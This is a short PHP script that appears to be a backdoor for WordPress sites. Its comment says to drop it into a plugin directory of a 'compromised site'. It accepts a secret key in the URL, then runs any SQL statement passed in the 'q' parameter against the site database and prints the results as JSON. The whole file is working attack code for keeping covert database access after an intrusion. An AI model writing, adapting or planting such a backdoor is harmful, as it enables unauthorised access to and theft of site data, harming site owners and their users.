<?php
/* SQL endpoint: ?k=KEY&q=<sql>  (runs through $wpdb, stripslashes handles WP magic quotes)
   drop into an existing plugin dir of the compromised site */
$K = 'CHANGE_ME_KEY';
if (($_GET['k'] ?? '') !== $K) { http_response_code(403); exit('no'); }
require dirname(__DIR__, 3) . '/wp-load.php';
header('Content-Type: text/plain; charset=utf-8');
global $wpdb;
$q = stripslashes($_GET['q'] ?? 'SELECT 1');
echo "ERR=" . $wpdb->last_error . PHP_EOL;
echo json_encode($wpdb->get_results($q, ARRAY_A),
    JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) . PHP_EOL;
